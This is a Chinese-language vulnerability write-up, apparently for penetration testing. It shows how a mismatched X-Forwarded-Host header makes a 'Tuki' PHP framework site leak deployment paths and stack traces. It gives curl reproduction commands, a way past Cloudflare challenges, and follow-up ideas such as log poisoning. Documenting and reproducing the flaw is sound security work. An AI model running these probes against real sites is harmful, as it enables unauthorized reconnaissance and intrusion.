# Tuki 自研 PHP 框架：X-Forwarded-Host 不一致触发未捕获 Error → display_errors 回显部署绝对路径与内部栈

## 结论
Tuki 框架在应用/日志引导层依赖「项目常量 + 真实 Host 校验」，请求带上任意**与真实 Host 不一致的
`X-Forwarded-Host`** 时，框架走到一个未定义常量（`PROJECT_CODE`）的日志分支，抛出未捕获 `Error`。
该部署生产环境 **display_errors = on**，异常被直接渲染进响应体，未认证即回显：

- 部署绝对路径与 docroot：`/var/www/<app>/...`
- 框架内部文件与行号：`vendor/tuki/framework/src/lib/log/MonoLogger.php:28`、`.../lib/Application.php(155)`
- 入口文件与包含链：`/var/www/<app>/web/index.php(26): require(...)`
- 调用栈：`MonoLogger.php(60): Tuki_MonoLogger::getLogger()` ← `Application.php(155): Tuki_MonoLogger::debug()`

由此可确认：调试态开启 + 拿到部署根/框架版本路径，为针对该 Tuki 部署的后续验证
（路径穿越、日志投毒、静态源码/备份读取、模板探测）提供情报。**本条本身不直接泄露数据或权限**，属低危 info-expose。

## 同框架的多条独立触发面（排查时都试）
| 部署 | 触发点 | 现象 | 参见 |
|---|---|---|---|
| corp 站（本条） | `X-Forwarded-Host` ≠ 真实 Host | 500/592B，`Undefined constant "PROJECT_CODE"`，触发早于路由 | 本条目 |
| 商户后台 | `GET /?r[]=index`（数组型路由参数） | 200/391B，`trim(): array given` in `library/Tuki.php:153` | `seagm-mch-io-tuki-display-errors-array-r-fatal-path-leak` |
| 会员 API | `POST /api/<业务接口>` 缺参 | 500，`ProjBaseUtils.php:119` 栈 | `seagm-member-check-user-account-verified-php-fatal-path-disc` |
三者共同点：**生产环境 display_errors 未关**，异常对象直接外泄。任一条命中即可判定该站为调试态部署。

## 前置条件
1. 公网可达；**不需要账号 / Cookie / Token / CSRF**。
2. 目标在 Cloudflare 后（响应头可见 `cf-apo-via: origin,host` 等）：curl 必须 `--noproxy '*'` 直连；
   若该 host 有 Managed Challenge 则需先用真浏览器过盾取 `cf_clearance`（绑定出口 IP + UA）。
3. 串行发送，间隔 ≥3s。
4. `X-Forwarded-Host` 取值用保留域（如 `artx.evil.example`），不要指向真实第三方。

## 请求与判据

### 0) 基线（必做，排除边缘页 / 静态源码下发 / SPA 兜底）
```http
GET / HTTP/2
Host: <真实Host>
User-Agent: <浏览器 UA>
```
期望：`HTTP/2 200`，正常首页（本例 31301B，text/html）。

### 1) 一击命中
```http
GET / HTTP/2
Host: <真实Host>
X-Forwarded-Host: artx.evil.example
User-Agent: <浏览器 UA>
```
期望：`HTTP/2 500`，约 592B，正文：
```html
Page is temporarily unavailable<br />
<b>Fatal error</b>:  Uncaught Error: Undefined constant "PROJECT_CODE"
 in /var/www/<app>/vendor/tuki/framework/src/lib/log/MonoLogger.php:28
Stack trace:
#0 .../MonoLogger.php(60): Tuki_MonoLogger::getLogger()
#1 .../lib/Application.php(155): Tuki_MonoLogger::debug()
#2 /var/www/<app>/web/index.php(26): require('...')
```

### 2) 证明触发点在路由/视图之前
```http
GET /zzq9k2m4-nonexist HTTP/2
Host: <真实Host>
X-Forwarded-Host: artx.evil.example
```
期望：同一个 500 / 592B 栈内容。
对照：去掉该头 → `404`，约 34B，软错 `{"code":404,"message":"Not found"}`。

### 3) 收敛判定：「XFH 与真实 Host 不一致」即触发
依次试 `真实Host` / `www.<域名>` / 全大写 / `真实Host.`（尾点）/ `真实Host:443`：
仅**完全等于真实 Host** 时为 200，其余全部 500/592B。

### 4) 排除其它头
`X-Forwarded-For`、`Forwarded`、`X-Real-IP` 任意值均无影响（仍 200）⇒ 这是 Host 相关业务逻辑的缺陷，
而非通用异常处理器被随机打崩。

## 判据小结
- 500 + 数百字节 + 纯 PHP `Fatal error` 正文（无 HTML 模板）⇒ display_errors 开启且异常未被捕获。
- 正文含 `/var/www/...`、`vendor/tuki/framework/...`、`web/index.php(...)` ⇒ 部署根与框架结构泄露。
- 同一栈对**任意路径**成立 ⇒ 触发早于路由，说明是引导层缺陷，与具体控制器无关。

## 失败时的常见原因
| 现象 | 原因 |
|---|---|
| 403 / `Just a moment` / 大体积边缘页 | 走了系统或平台代理，或该 host 有 CF 挑战（需过盾 + 同 UA + `--noproxy '*'`） |
| 500 / 0B 无栈 | 该部署关闭 display_errors 或全局异常 handler 接管；改试同框架其它触发面（`?r[]` 数组、业务接口缺参） |
| XFH=真实 Host 也 500 | 框架认定的「本域」写法有差异（尾点、`:443`、大小写、别名域），按第 3 步枚举 |
| 任意路径都 200 | 命中 CDN 缓存，加随机 query 或换 UA 复测 |

## 复现命令
```bash
H='https://<HOST>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 ... Chrome/131.0.0.0 Safari/537.36'

curl -sS --noproxy '*' -H "User-Agent: $UA" -o base.html \
     -w 'base %{http_code} %{size_download}\n' "$H/"

curl -sS --noproxy '*' -H "User-Agent: $UA" -H 'X-Forwarded-Host: artx.evil.example' \
     -D h.hdr -o h.body -w 'xfh %{http_code} %{size_download}\n' "$H/"
grep -oE '/var/www/[A-Za-z0-9_./-]+' h.body | sort -u

curl -sS --noproxy '*' -H "User-Agent: $UA" -H 'X-Forwarded-Host: artx.evil.example' \
     -w '\n%{http_code} %{size_download}\n' "$H/zzq9k2m4-nonexist"
```

## 后续利用方向（需另行验证，勿直接当结论写）
- 拿到 docroot 后可尝试 `web/`、`vendor/tuki/` 下的静态/备份/日志路径命名空间探测。
- 日志投毒：若 MonoLogger 写入 web 可达目录，配合可控的异常消息内容构造落地文件（需确认目录可写）。
- 若框架版本路径可识别，比对该 Tuki 版本已知问题。